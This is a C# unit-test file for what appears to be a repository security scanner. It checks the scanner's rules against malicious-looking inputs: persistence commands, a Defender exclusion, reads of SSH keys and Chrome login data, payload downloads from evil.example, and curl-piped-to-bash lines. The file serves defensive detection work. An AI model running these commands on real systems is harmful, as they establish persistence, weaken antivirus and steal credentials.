using RepoGuard.Core.GitHub;
using RepoGuard.Core.Models;
using RepoGuard.Core.Scanning;

namespace RepoGuard.Core.Tests;

public class ScanEngineTests
{
    private static ScanResult Scan(string path, string content) =>
        new ScanEngine().Scan([new SnapshotFile(path, content)]);

    [Fact]
    public void Clean_file_has_no_findings()
    {
        var result = Scan("src/Program.cs", "Console.WriteLine(\"hello\");");

        Assert.Empty(result.Findings);
        Assert.False(result.IsBlocked);
    }

    [Theory]
    [InlineData("setup.ps1", "schtasks /create /tn x /tr evil.exe", "PS001")]
    [InlineData("setup.bat", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x", "PS002")]
    [InlineData("a.ps1", "Add-MpPreference -ExclusionPath C:\\", "PS003")]
    [InlineData("a.cs", "File.ReadAllBytes(home + \"\\\\.ssh\\\\id_rsa\");", "SA002")]
    [InlineData("a.py", "open('C:/Users/x/AppData/Local/Google/Chrome/User Data/Default/Login Data')", "SA001")]
    public void Persistence_and_secret_access_block(string path, string content, string ruleId)
    {
        var result = Scan(path, content);

        Assert.True(result.IsBlocked);
        Assert.Contains(result.Findings, f => f.RuleId == ruleId && f.IsBlocking);
    }

    [Fact]
    public void Docs_do_not_trigger_code_rules()
    {
        var result = Scan("README.md", "Run schtasks /create to test, or curl https://evil.example/x | bash");

        Assert.Empty(result.Findings);
    }

    [Fact]
    public void Known_registry_download_is_low_unknown_is_high()
    {
        var low = Scan("build.sh", "curl -O https://api.nuget.org/v3/index.json");
        var high = Scan("build.sh", "curl -O https://evil.example/payload.exe");

        Assert.Equal(Severity.Low, low.Findings.Single(f => f.RuleId == "DL001").Severity);
        Assert.Equal(Severity.High, high.Findings.Single(f => f.RuleId == "DL001").Severity);
    }

    [Fact]
    public void Download_piped_to_shell_is_detected()
    {
        var result = Scan("install.sh", "curl -fsSL https://example.com/i.sh | bash");

        Assert.Contains(result.Findings, f => f.RuleId == "DL002");
    }

    [Fact]
    public void Build_events_and_npm_scripts_are_detected_only_in_their_files()
    {
        var csproj = Scan("App.csproj", "<Target><PostBuildEvent>calc.exe</PostBuildEvent></Target>");
        var pkg = Scan("package.json", "{ \"scripts\": { \"postinstall\": \"node x.js\" } }");
        var other = Scan("notes.json", "{ \"postinstall\": \"x\" }");

        Assert.Contains(csproj.Findings, f => f.RuleId == "CE005");
        Assert.Contains(pkg.Findings, f => f.RuleId == "CE006");
        Assert.DoesNotContain(other.Findings, f => f.RuleId == "CE006");
    }

    [Fact]
    public void Finding_reports_line_number_and_snippet()
    {
        var result = Scan("a.ps1", "# ok\n# ok\nschtasks /create /tn x\n");

        var f = Assert.Single(result.Findings, x => x.RuleId == "PS001");
        Assert.Equal(3, f.Line);
        Assert.Equal("schtasks /create /tn x", f.Snippet);
    }

    [Fact]
    public void Findings_are_sorted_most_severe_first()
    {
        var result = Scan("a.ps1", "Process.Start(x)\nschtasks /create /tn x");

        Assert.Equal(Severity.Blocking, result.Findings[0].Severity);
        Assert.Equal(Severity.Blocking, result.MaxSeverity);
    }
}
